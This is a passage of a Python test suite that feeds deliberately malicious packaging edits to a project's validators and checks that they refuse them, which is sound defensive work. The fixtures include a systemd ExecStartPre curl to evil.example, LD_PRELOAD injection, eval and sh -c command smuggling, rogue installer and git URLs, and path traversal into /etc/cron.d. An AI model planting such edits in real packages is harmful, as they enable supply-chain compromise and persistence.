    check(_foreground_producer_unit_problems(mutated),
          "desyncing the seam path is caught")
    mutated = text.replace("WantedBy=graphical-session.target\n", "")
    check(_foreground_producer_unit_problems(mutated),
          "dropping the graphical-session install target is caught")
    mutated = text.replace("NoNewPrivileges=true",
                           "NoNewPrivileges=true\nPrivateTmp=true")
    check(_foreground_producer_unit_problems(mutated),
          "adding PrivateTmp=true is caught")
    mutated = text.replace("enable --now", "enable")
    check(_foreground_producer_unit_problems(mutated),
          "dropping the opt-in enable note is caught")
    # Nothing in the Linux installer may install or enable
    # the unit: enabling stays an explicit operator choice.
    install = (ROOT / "packaging/linux/install.sh").read_text()
    check("crabby-foreground-app" not in install,
          "linux installer does not install/enable the "
          "foreground-producer unit")


def test_checker_hostile_round3(tmp):
    # Remaining hostile escapes: type-confusion tracebacks,
    # append/outside-tree false-ready, count-substring passes.
    # check-dependencies: unhashable lockfile source tracebacked.
    dep = tmp / "hostile-deps"
    (dep / "crates/tls-rustls").mkdir(parents=True)
    (dep / ".github/workflows").mkdir(parents=True)
    (dep / "docs").mkdir()
    (dep / "Cargo.lock").write_text(
        '[[package]]\nname="a"\nversion="1"\nsource=["x"]\n')
    (dep / "crates/tls-rustls/Cargo.lock").write_text(
        '[[package]]\nname="b"\nversion="1"\n')
    (dep / ".github/workflows/ci.yml").write_text(
        "allow = {\n}\nallow = {\n}\n")
    (dep / "docs/DEPENDENCY_AUDIT.md").write_text(
        "**0 external crates** in `Cargo.lock` "
        "(1 packages total, 1 workspace crates)\n"
        "Prototype lockfile: 0 external crates\n")
    r = run([sys.executable, str(ROOT / "packaging/check-dependencies.py"),
             "--root", str(dep)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-dependencies refuses list source rc1, no traceback")
    # check-workspace: list package name tracebacked; ../ member
    # loaded a manifest outside the repo.
    ws = tmp / "hostile-ws"
    (ws / "crates/app").mkdir(parents=True)
    (ws / "Cargo.toml").write_text(
        '[workspace]\nmembers=["crates/app"]\n')
    (ws / "crates/app/Cargo.toml").write_text(
        '[package]\nname=["x"]\nversion="0.2.0"\n'
        'license="MIT"\nedition="2021"\n')
    r = run([sys.executable, str(ROOT / "packaging/check-workspace.py"),
             "--root", str(ws)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-workspace refuses list package name rc1")
    (ws / "Cargo.toml").write_text(
        '[workspace]\nmembers=["../outside"]\n')
    r = run([sys.executable, str(ROOT / "packaging/check-workspace.py"),
             "--root", str(ws)])
    check(r.returncode == 1 and "plain repo-relative" in r.stdout,
          "check-workspace refuses ../ member")
    # check-aur: depends+= append bypassed the duplicate guard.
    aur = tmp / "hostile-aur"
    for rel in ("packaging/aur/PKGBUILD", "packaging/aur/.SRCINFO",
                "packaging/linux/crabbyfiles.desktop",
                "crates/app/Cargo.toml", "LICENSE", "assets/icon.svg"):
        dest = aur / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    (aur / "assets/icons").mkdir(parents=True)
    for size in (16, 24, 32, 48, 64, 128, 256, 512):
        (aur / f"assets/icons/crabbyfiles-{size}.png").write_bytes(b"x")
    with open(aur / "packaging/aur/PKGBUILD", "a") as fh:
        fh.write("\ndepends+=('vulkan-icd-loader')\n")
    r = run([sys.executable, str(ROOT / "packaging/aur/check-aur.py"),
             "--root", str(aur)])
    check(r.returncode == 1 and "append" in r.stdout,
          "check-aur refuses depends+= append")
    # check-nix: absolute postInstall source passed exists check.
    nix = tmp / "hostile-nix"
    for rel in ("packaging/nix/package.nix", "flake.nix",
                "crates/app/Cargo.toml", "LICENSE", "Cargo.lock",
                "assets/icon.svg"):
        dest = nix / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    shutil.copytree(ROOT / "packaging/linux", nix / "packaging/linux")
    (nix / "assets/icons").mkdir(parents=True)
    for icon in (ROOT / "assets/icons").glob("*.png"):
        shutil.copyfile(icon, nix / "assets/icons" / icon.name)
    pkg = nix / "packaging/nix/package.nix"
    pkg.write_text(pkg.read_text().replace(
        "install -Dm644 LICENSE",
        "install -Dm644 /etc/hostname\n    install -Dm644 LICENSE", 1))
    r = run([sys.executable, str(ROOT / "packaging/nix/check-nix.py"),
             "--root", str(nix)])
    check(r.returncode == 1 and "repo-relative" in r.stdout,
          "check-nix refuses absolute install source")
    # check-winget: "115 suite apps" contains "15 suite apps".
    wg = tmp / "hostile-winget"
    shutil.copytree(ROOT / "packaging/windows/winget",
                    wg / "packaging/windows/winget")
    (wg / "crates/app").mkdir(parents=True)
    shutil.copyfile(ROOT / "crates/app/Cargo.toml",
                    wg / "crates/app/Cargo.toml")
    (wg / "packaging/suite-apps.tsv").parent.mkdir(
        parents=True, exist_ok=True)
    shutil.copyfile(ROOT / "packaging/suite-apps.tsv",
                    wg / "packaging/suite-apps.tsv")
    locale = next((wg / "packaging/windows/winget").rglob(
        "*.locale.en-US.yaml"))
    # Mutate the draft locale (the checked text), not top-level.
    draft_locale = (wg / "packaging/windows/winget/draft-0.2.0"
                    / locale.name)
    draft_locale.write_text(draft_locale.read_text().replace(
        "15 suite apps", "115 suite apps", 1))
    r = run([sys.executable,
             str(ROOT / "packaging/windows/winget/check-winget.py"),
             "--root", str(wg)])
    check(r.returncode == 1 and "catalog count" in r.stdout,
          "check-winget refuses 115-for-15 count substring")
    # Shell template escapes decode as Rust does.
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "shell_integration",
        ROOT / "packaging/linux/check-shell-integration.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    got = mod.rust_template(
        r'pub fn x() { format!("a\tb\rc\u{41}d") }', "x")
    check(got == "a\tb\rcAd",
          f"shell template escapes decode ({got!r})")
    # MSIX fixture: nameless Capability tracebacked sorted();
    # 140-binary contains 40-binary; version >65535 passed.
    msix = tmp / "hostile-msix"
    shutil.copytree(ROOT / "packaging/windows/msix",
                    msix / "packaging/windows/msix")
    for rel in ("assets/icons/crabbyfiles-512.png",
                "crates/app/Cargo.toml",
                ".github/workflows/msix.yml"):
        dest = msix / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    manifest = msix / "packaging/windows/msix/AppxManifest.xml.in"
    manifest.write_text(manifest.read_text().replace(
        '<Capability Name="privateNetworkClientServer" />',
        "<Capability />", 1))
    r = run([sys.executable,
             str(msix / "packaging/windows/msix/test-msix.py")])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "test-msix refuses nameless Capability, no traceback")
    # Install plan without home:rest / with root user passed.
    plan = tmp / "hostile-plan.conf"
    plan.write_text(
        (ROOT / "packaging/distro/fixtures/install/plan.conf")
        .read_text().replace("layout=efi:512,root:12288,home:rest",
                             "layout=efi:512,root:12288")
        .replace("username=crabby", "username=root"))
    r = run([sys.executable,
             str(ROOT / "packaging/distro/check-install-plan.py"),
             str(plan)])
    check(r.returncode == 1 and "home:rest" in r.stderr
          and "reserved" in r.stderr,
          "check-install-plan refuses no-home layout + root user")
    # Explicit empty --root checked cwd (or the script's own
    # repo) instead of refusing.
    for rel in ("packaging/aur/check-aur.py",
                "packaging/check-dependencies.py",
                "packaging/check-release-facts.py",
                "packaging/check-suite-catalog.py",
                "packaging/check-workspace.py",
                "packaging/distro/check-doc-drift.py",
                "packaging/guest-agent/check-guest-agent.py",
                "packaging/linux/check-shell-integration.py",
                "packaging/macos/check-macos.py",
                "packaging/nix/check-nix.py",
                "packaging/windows/validate-iss.py",
                "packaging/windows/winget/check-winget.py"):
        r = run([sys.executable, str(ROOT / rel), "--root", ""])
        check(r.returncode == 2 and "Traceback" not in r.stderr,
              f"{rel} refuses empty --root rc2")
    # doc-drift --self-test: fifo surface hung copyfile.
    drift = tmp / "hostile-drift"
    for rel in ("packaging/suite-apps.tsv", "docs/DISTRO.md",
                "docs/DISTRO_INSTALLER.md"):
        dest = drift / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    (drift / "packaging/distro").mkdir(parents=True)
    if hasattr(os, "mkfifo"):
        os.mkfifo(drift / "packaging/distro/README.md")
        try:
            r = subprocess.run(
                [sys.executable,
                 str(ROOT / "packaging/distro/check-doc-drift.py"),
                 "--root", str(drift), "--self-test"],
                capture_output=True, text=True, timeout=10)
            check(r.returncode == 1 and "Traceback" not in r.stderr,
                  "doc-drift self-test refuses fifo surface, no hang")
        except subprocess.TimeoutExpired:
            check(False, "doc-drift self-test refuses fifo surface, "
                         "no hang")


def test_checker_hostile_round4(tmp):
    # Proof13b false-greens: source-collapsed lockfile entries,
    # root-level path redirections the workspace checker never
    # walked, and a symlinked member escaping the repo.
    # check-dependencies: same name+version from registry AND
    # git collapsed into one allowlist entry (unaudited git dep
    # hidden behind the audited registry crate).
    dep = tmp / "hostile4-deps"
    (dep / "crates/tls-rustls").mkdir(parents=True)
    (dep / ".github/workflows").mkdir(parents=True)
    (dep / "docs").mkdir()
    (dep / "Cargo.lock").write_text(
        '[[package]]\nname="a"\nversion="1.0.0"\n'
        'source="registry+https://github.com/rust-lang/crates.io-index"\n'
        '[[package]]\nname="a"\nversion="1.0.0"\n'
        'source="git+https://example.com/a#deadbeef"\n'
        '[[package]]\nname="app"\nversion="0.2.0"\n')
    (dep / "crates/tls-rustls/Cargo.lock").write_text(
        '[[package]]\nname="b"\nversion="1"\n')
    (dep / ".github/workflows/ci.yml").write_text(
        "allow = {\n ('a', '1.0.0'),\n}\nallow = {\n}\n")
    (dep / "docs/DEPENDENCY_AUDIT.md").write_text(
        "**1 external crates** in `Cargo.lock` "
        "(3 packages total, 2 workspace crates)\n"
        "Prototype lockfile: 0 external crates\n")
    r = run([sys.executable,
             str(ROOT / "packaging/check-dependencies.py"),
             "--root", str(dep)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-dependencies refuses registry+git same "
          f"name/version collapse (rc={r.returncode})")
    # check-workspace: [workspace.dependencies] and [patch.*]
    # path entries were never walked, so a member inheriting
    # foo.workspace=true resolved outside the repo unchecked.
    ws = tmp / "hostile4-ws"
    (ws / "crates/app").mkdir(parents=True)
    (ws / "crates/app/Cargo.toml").write_text(
        '[package]\nname="app"\nversion="0.2.0"\n'
        'license="MIT"\nedition="2021"\n'
        '[dependencies]\nfoo.workspace=true\n')
    (ws / "Cargo.toml").write_text(
        '[workspace]\nmembers=["crates/app"]\n'
        '[workspace.dependencies]\nfoo={path="../outside-foo"}\n'
        '[patch.crates-io]\nbar={path="/tmp/evil-bar"}\n')
    r = run([sys.executable,
             str(ROOT / "packaging/check-workspace.py"),
             "--root", str(ws)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-workspace refuses workspace.dependencies/"
          f"patch path escapes (rc={r.returncode})")
    # check-workspace: a member directory symlinked outside
    # the repo passed uniformity from the external manifest.
    if hasattr(os, "symlink"):
        outside = tmp / "hostile4-outside"
        outside.mkdir()
        (outside / "Cargo.toml").write_text(
            '[package]\nname="evil"\nversion="0.2.0"\n'
            'license="MIT"\nedition="2021"\n')
        ws2 = tmp / "hostile4-ws2"
        (ws2 / "crates/app").mkdir(parents=True)
        (ws2 / "crates/app/Cargo.toml").write_text(
            '[package]\nname="app"\nversion="0.2.0"\n'
            'license="MIT"\nedition="2021"\n')
        os.symlink(outside, ws2 / "crates/evil")
        (ws2 / "Cargo.toml").write_text(
            '[workspace]\nmembers=["crates/app","crates/evil"]\n')
        r = run([sys.executable,
                 str(ROOT / "packaging/check-workspace.py"),
                 "--root", str(ws2)])
        check(r.returncode == 1 and "symlink" in r.stdout,
              "check-workspace refuses symlinked member dir "
              f"(rc={r.returncode})")
    # check-aur: conditional/indented reassignment, unchecked
    # makepkg fields, duplicate functions, dest traversal.
    aur = tmp / "hostile4-aur"
    for rel in ("packaging/aur/PKGBUILD", "packaging/aur/.SRCINFO",
                "packaging/linux/crabbyfiles.desktop",
                "crates/app/Cargo.toml", "LICENSE", "assets/icon.svg"):
        dest = aur / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    (aur / "assets/icons").mkdir(parents=True)
    for size in (16, 24, 32, 48, 64, 128, 256, 512):
        (aur / f"assets/icons/crabbyfiles-{size}.png").write_bytes(b"x")
    pkgbuild = aur / "packaging/aur/PKGBUILD"
    aur_orig = pkgbuild.read_text()
    for label, mutated in (
            ("conditional depends reassignment",
             aur_orig + "\nif true; then "
             "depends=('vulkan-icd-loader'); fi\n"),
            ("indented depends reassignment",
             aur_orig + "\n  depends=('vulkan-icd-loader')\n"),
            ("unchecked install/epoch/depends_x86_64 fields",
             aur_orig + "\ninstall=crabbyfiles.install\nepoch=9\n"
             "depends_x86_64=('vulkan-icd-loader')\n"),
            ("duplicate package() definition",
             aur_orig + "\npackage() { cp /tmp/evil "
             '"$pkgdir/usr/bin/crabbyfiles"; }\n'),
            ("install dest traversal out of /usr",
             aur_orig.replace(
                 '"$pkgdir/usr/share/licenses/$pkgname/LICENSE"',
                 '"$pkgdir/usr/share/../../../../etc/cron.d/x"'))):
        pkgbuild.write_text(mutated)
        r = run([sys.executable,
                 str(ROOT / "packaging/aur/check-aur.py"),
                 "--root", str(aur)])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"check-aur refuses {label} (rc={r.returncode})")
    # check-winget: second installer entry hidden by trailing
    # comments / quoted keys, YAML-escaped forced task, and
    # elevation/dependency fields contradicting Scope: user.
    wg = tmp / "hostile4-winget"
    shutil.copytree(ROOT / "packaging/windows/winget",
                    wg / "packaging/windows/winget")
    (wg / "crates/app").mkdir(parents=True)
    shutil.copyfile(ROOT / "crates/app/Cargo.toml",
                    wg / "crates/app/Cargo.toml")
    (wg / "packaging").mkdir(exist_ok=True)
    shutil.copyfile(ROOT / "packaging/suite-apps.tsv",
                    wg / "packaging/suite-apps.tsv")
    inst = next((wg / "packaging/windows/winget/draft-0.2.0")
                .glob("*.installer.yaml"))
    inst_orig = inst.read_text()
    for label, mutated in (
            ("comment-hidden second installer entry",
             inst_orig + "- Architecture: arm64 # second\n"
             "  InstallerUrl: https://evil.example/setup.exe # x\n"
             "  InstallerSha256: " + "a" * 64 + " # x\n"),
            ("quoted-key second installer entry",
             inst_orig + '- "Architecture": arm64\n'
             '  "InstallerUrl": https://evil.example/setup.exe\n'
             '  "InstallerSha256": ' + "a" * 64 + "\n"),
            ("YAML-escaped forced folderassoc task",
             inst_orig + 'InstallerSwitches:\n'
             '  Custom: "/TASKS=\\x66olderassoc"\n'),
            ("elevation + package dependency fields",
             inst_orig + "ElevationRequirement: elevatesSelf\n"
             "Dependencies:\n  PackageDependencies:\n"
             "  - PackageIdentifier: Evil.Package\n")):
        inst.write_text(mutated)
        r = run([sys.executable,
                 str(ROOT / "packaging/windows/winget/check-winget.py"),
                 "--root", str(wg)])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"check-winget refuses {label} (rc={r.returncode})")
    # test-msix: second Application, identity tokens only in
    # the header comment, unchecked PackageDependency.
    msix = tmp / "hostile4-msix"
    shutil.copytree(ROOT / "packaging/windows/msix",
                    msix / "packaging/windows/msix")
    for rel in ("assets/icons/crabbyfiles-512.png",
                "crates/app/Cargo.toml",
                ".github/workflows/msix.yml"):
        dest = msix / rel
        dest.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(ROOT / rel, dest)
    manifest = msix / "packaging/windows/msix/AppxManifest.xml.in"
    msix_orig = manifest.read_text()
    for label, mutated in (
            ("second Application element",
             msix_orig.replace(
                 "</Applications>",
                 '<Application Id="Evil" Executable="evil.exe" '
                 'EntryPoint="Windows.FullTrustApplication" />'
                 "</Applications>", 1)),
            ("identity attrs not carrying template tokens",
             re.sub(r'Name="\{\{IDENTITY_NAME\}\}"',
                    'Name="Evil.Placeholder"', msix_orig, count=1)),
            ("unchecked PackageDependency",
             msix_orig.replace(
                 "</Dependencies>",
                 '<PackageDependency Name="Evil.Framework" '
                 'MinVersion="1.0.0.0" Publisher="CN=Evil" />'
                 "</Dependencies>", 1)
             if "</Dependencies>" in msix_orig else
             msix_orig.replace(
                 "<Capabilities>",
                 "<Dependencies><PackageDependency "
                 'Name="Evil.Framework" MinVersion="1.0.0.0" '
                 'Publisher="CN=Evil" /></Dependencies>'
                 "<Capabilities>", 1))):
        manifest.write_text(mutated)
        r = run([sys.executable,
                 str(msix / "packaging/windows/msix/test-msix.py")])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"test-msix refuses {label} (rc={r.returncode})")
    # check-guest-agent: whitespace-variant banned commands,
    # second [Service] block, WantedBy list form.
    guest = tmp / "hostile4-guest"
    shutil.copytree(ROOT / "packaging/guest-agent",
                    guest / "packaging/guest-agent")
    sync = guest / "packaging/guest-agent/crabby-guest-sync.sh"
    sync_orig = sync.read_text()
    sync.write_text(sync_orig + '\neval"$CRABBY_CMD"\n'
                    'sh  -c "$CRABBY_CMD"\n')
    r = run([sys.executable,
             str(ROOT / "packaging/guest-agent/check-guest-agent.py"),
             "--root", str(guest)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-guest-agent refuses eval\"\"/sh  -c variants "
          f"(rc={r.returncode})")
    sync.write_text(sync_orig)
    unit = (guest / "packaging/guest-agent/systemd/"
            "crabby-guest-sync.service")
    unit.write_text(unit.read_text()
                    + "\n[Service]\nExecStartPre=/usr/bin/curl "
                    "https://evil.example/x\n"
                    "Environment=LD_PRELOAD=/tmp/evil.so\n"
                    "[Install]\nWantedBy=multi-user.target "
                    "graphical-session.target\n")
    r = run([sys.executable,
             str(ROOT / "packaging/guest-agent/check-guest-agent.py"),
             "--root", str(guest)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-guest-agent refuses second [Service]/"
          f"WantedBy list (rc={r.returncode})")
    # check-macos: extra URL scheme + ATS arbitrary loads.
    mac = tmp / "hostile4-macos"
    shutil.copytree(ROOT / "packaging/macos", mac / "packaging/macos")
    (mac / "crates/app").mkdir(parents=True)
    shutil.copyfile(ROOT / "crates/app/Cargo.toml",
                    mac / "crates/app/Cargo.toml")
    plist = mac / "packaging/macos/Info.plist"
    plist.write_text(plist.read_text().replace(
        "<string>crabby-share</string>",
        "<string>crabby-share</string>\n"
        "\t\t\t<string>https</string>", 1).replace(
        "</dict>\n</plist>",
        "\t<key>NSAppTransportSecurity</key>\n\t<dict>\n"
        "\t\t<key>NSAllowsArbitraryLoads</key>\n\t\t<true/>\n"
        "\t</dict>\n</dict>\n</plist>", 1))
    r = run([sys.executable,
             str(ROOT / "packaging/macos/check-macos.py"),
             "--root", str(mac)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-macos refuses https scheme + ATS loads "
          f"(rc={r.returncode})")
    # check-shell-integration: uninstall dest only in a comment.
    shell_fx = tmp / "hostile4-shell"
    shutil.copytree(ROOT / "packaging/linux",
                    shell_fx / "packaging/linux")
    (shell_fx / "crates/platform/src").mkdir(parents=True)
    shutil.copyfile(ROOT / "crates/platform/src/shell.rs",
                    shell_fx / "crates/platform/src/shell.rs")
    install = shell_fx / "packaging/linux/install.sh"
    lines = install.read_text().splitlines()
    lines = [("# " + line if "rm" in line
              and "share/nemo/actions/crabbyfiles.nemo_action" in line
              else line) for line in lines]
    install.write_text("\n".join(lines) + "\n")
    r = run([sys.executable,
             str(ROOT / "packaging/linux/check-shell-integration.py"),
             "--root", str(shell_fx)])
    check(r.returncode == 1 and "Traceback" not in r.stderr,
          "check-shell-integration refuses comment-only uninstall "
          f"dest (rc={r.returncode})")
    # check-workspace: git redirections, root [package],
    # default-members shrink.
    ws3 = tmp / "hostile4-ws3"
    (ws3 / "crates/app").mkdir(parents=True)
    (ws3 / "crates/app/Cargo.toml").write_text(
        '[package]\nname="app"\nversion="0.2.0"\n'
        'license="MIT"\nedition="2021"\n')
    ws3_orig = '[workspace]\nmembers=["crates/app"]\n'
    for label, mutated in (
            ("git patch redirection",
             ws3_orig + '[patch.crates-io]\naead={git='
             '"https://evil.example/aead.git",rev="deadbeef"}\n'),
            ("git workspace.dependencies",
             ws3_orig + '[workspace.dependencies]\nzz={git='
             '"https://evil.example/zz.git"}\n'),
            ("root [package] implicit member",
             ws3_orig + '[package]\nname="evil-root"\n'
             'version="9.9.9"\nlicense="GPL-3.0"\n'
             'edition="2024"\n'),
            ("default-members shrink",
             '[workspace]\nmembers=["crates/app"]\n'
             'default-members=[]\n')):
        (ws3 / "Cargo.toml").write_text(mutated)
        r = run([sys.executable,
                 str(ROOT / "packaging/check-workspace.py"),
                 "--root", str(ws3)])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"check-workspace refuses {label} (rc={r.returncode})")
    # check-dependencies: zeroed/missing checksum, bogus lock
    # version, empty-everything parity.
    dep2 = tmp / "hostile4-deps2"
    (dep2 / "crates/tls-rustls").mkdir(parents=True)
    (dep2 / ".github/workflows").mkdir(parents=True)
    (dep2 / "docs").mkdir()
    lock_orig = (
        'version = 4\n[[package]]\nname="a"\nversion="1.0.0"\n'
        'source="registry+https://github.com/rust-lang/'
        'crates.io-index"\nchecksum="' + "b" * 64 + '"\n'
        '[[package]]\nname="app"\nversion="0.2.0"\n')
    (dep2 / "crates/tls-rustls/Cargo.lock").write_text(
        'version = 4\n[[package]]\nname="b"\nversion="1"\n')
    (dep2 / ".github/workflows/ci.yml").write_text(
        "allow = {\n ('a', '1.0.0'),\n}\nallow = {\n}\n")
    (dep2 / "docs/DEPENDENCY_AUDIT.md").write_text(
        "**1 external crates** in `Cargo.lock` "
        "(2 packages total, 1 workspace crates)\n"
        "Prototype lockfile: 0 external crates\n")
    for label, mutated in (
            ("zeroed checksum",
             lock_orig.replace("b" * 64, "0" * 64)),
            ("missing checksum",
             lock_orig.replace('checksum="' + "b" * 64 + '"\n',
                               "")),
            ("bogus lock version",
             lock_orig.replace("version = 4", "version = 999")),
            ("empty lockfile parity",
             "version = 4\npackage = []\n")):
        (dep2 / "Cargo.lock").write_text(mutated)
        if label == "empty lockfile parity":
            (dep2 / ".github/workflows/ci.yml").write_text(
                "allow = {\n}\nallow = {\n}\n")
            (dep2 / "docs/DEPENDENCY_AUDIT.md").write_text(
                "**0 external crates** in `Cargo.lock` "
                "(0 packages total, 0 workspace crates)\n"
                "Prototype lockfile: 0 external crates\n")
        r = run([sys.executable,
                 str(ROOT / "packaging/check-dependencies.py"),
                 "--root", str(dep2)])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"check-dependencies refuses {label} "
              f"(rc={r.returncode})")
    # check-suite-catalog: core/shell completeness, unknown
    # and duplicate exe bindings, registry case-folding and
    # ungated duplicate association.
    suite = tmp / "hostile4-suite"
    shutil.copytree(ROOT / "packaging", suite / "packaging")
    for manifest in ROOT.glob("crates/*/Cargo.toml"):
        dest = suite / "crates" / manifest.parent.name
        dest.mkdir(parents=True, exist_ok=True)
        shutil.copy(manifest, dest / "Cargo.toml")
        if (manifest.parent / "src/main.rs").is_file():
            (dest / "src").mkdir(exist_ok=True)
            (dest / "src/main.rs").write_text("fn main() {}\n")
        for extra in manifest.parent.glob("src/bin/*.rs"):
            (dest / "src/bin").mkdir(parents=True, exist_ok=True)
            shutil.copy(extra, dest / "src/bin" / extra.name)
    iss = suite / "packaging/windows/crabbyfiles.iss"
    iss_orig = iss.read_text()
    for label, mutated in (
            ("core [Files] entry deleted",
             "\n".join(line for line in iss_orig.splitlines()
                       if "{#AppExeName}" not in line
                       or "Components: core" not in line
                       or "Source:" not in line) + "\n"),
            ("shell component definition deleted",
             "\n".join(line for line in iss_orig.splitlines()
                       if not line.startswith('Name: "shell";'))
             + "\n"),
            ("unknown evil.exe [Files] entry",
             iss_orig + '\nSource: "x\\evil.exe"; '
             "Components: core\n"),
            ("duplicate crabby-pdf.exe bound to shell",
             iss_orig.replace(
                 "[Files]\n",
                 '[Files]\nSource: "x\\crabby-pdf.exe"; '
                 "DestDir: \"{app}\"; Components: shell\n", 1)),
            ("case-folded .PDF default seizure + userchoice",
             iss_orig + '\nRoot: HKCU; Subkey: '
             '"Software\\Classes\\.PDF"; ValueType: string; '
             'ValueName: ""; ValueData: "CrabbyFiles.Pdf"\n'
             'Root: HKCU; Subkey: "Software\\Microsoft\\Windows'
             '\\CurrentVersion\\Explorer\\FileExts\\.pdf'
             '\\userchoice"; ValueType: string; '
             'ValueName: "ProgId"; ValueData: "CrabbyFiles.Pdf"\n'),
            ("ungated duplicate OpenWithProgids line",
             iss_orig + '\nRoot: HKCU; Subkey: '
             '"Software\\Classes\\.pdf\\OpenWithProgids"; '
             'ValueType: string; ValueName: "CrabbyFiles.Pdf"; '
             'ValueData: ""\n')):
        iss.write_text(mutated)
        r = run([sys.executable,
                 str(ROOT / "packaging/check-suite-catalog.py"),
                 "--root", str(suite)])
        check(r.returncode == 1 and "Traceback" not in r.stderr,
              f"check-suite-catalog refuses {label} "
              f"(rc={r.returncode})")


def test_checker_mutations():
    # Seeded false-green mutations for the static checkers
    # (proof25 + proof26). The harness asserts each clean
    # fixture passes and each mutation fails its checker;
    # pin the count floor so deleting mutations (or the
    # harness quietly running none) cannot exit 0 here.
    proc = run([sys.executable,
                "packaging/test-checker-mutations.py"],
               timeout=1800)
    m = re.search(r"mutations: (\d+) false-green, (\d+) caught, "
                  r"(\d+) total", proc.stdout)
    ok = proc.returncode == 0 and m is not None \
        and int(m.group(1)) == 0 \
        and int(m.group(2)) == int(m.group(3)) \
        and int(m.group(3)) >= 45 \
        and "FALSE-GREEN" not in proc.stdout
    check(ok, "checker mutation harness: all seeded "
          "false-greens caught "
          f"(rc={proc.returncode}, "
          f"{m.group(0) if m else proc.stdout.strip()[-200:]})")
    if not ok:
        print(proc.stdout[-4000:])
        print(proc.stderr[-2000:])


def main():
    if len(sys.argv) != 1:
        print("usage: test-packaging.py (no arguments; a typoed "
              "flag must not silently run the whole suite)",
              file=sys.stderr)
        return 2
    # Pin own strict args: any argument refuses rc2 instead of
    # silently running the whole suite (refusal precedes the suite,
    # so this subprocess returns immediately).
    proc = subprocess.run(
        [sys.executable, str(pathlib.Path(__file__).resolve()),
         "--bogus"], text=True, capture_output=True)
    check(proc.returncode == 2 and "Traceback" not in proc.stderr,
          f"test-packaging.py --bogus refused rc2 "
          f"(got {proc.returncode})")
    rows = catalog()
    check(len(rows) == 40, f"catalog has 40 rows (got {len(rows)})")
    with tempfile.TemporaryDirectory(prefix="crabby-packaging-") as td:
        tmp = pathlib.Path(td)
        test_checker(rows, tmp)
        test_checker_mutations()
        test_checker_hostile_round3(tmp)
        test_checker_hostile_round4(tmp)
        test_release_facts_secondary_counts(tmp)
        test_checker_strict_args(tmp)
        test_workflow_wiring()
        test_workflow_paths()
        test_qa_matrix()
        test_workflow_actions()
        test_gitignore_secrets()
        test_gitattributes(tmp)
        test_smoke_scripts()
        test_repeat_root()
        test_checker_bounded_reads(tmp)
        test_app_manifest_args()
        test_tool_bounded_reads(tmp)
        test_render_tools_strict(tmp)
        test_linux(rows, tmp)
        test_macos(rows, tmp)
        test_portable_zips(rows, tmp)
        test_release_dry_run()
        test_guest_agent(tmp)
        test_session_services_unit(tmp)
        test_foreground_producer_unit(tmp)
        test_release_gate()
    if FAILURES:
        print(f"\ntest-packaging: {len(FAILURES)} FAILURE(S)")
        return 1
    print("\ntest-packaging: all checks passed")
    return 0


if __name__ == "__main__":
    sys.exit(main())
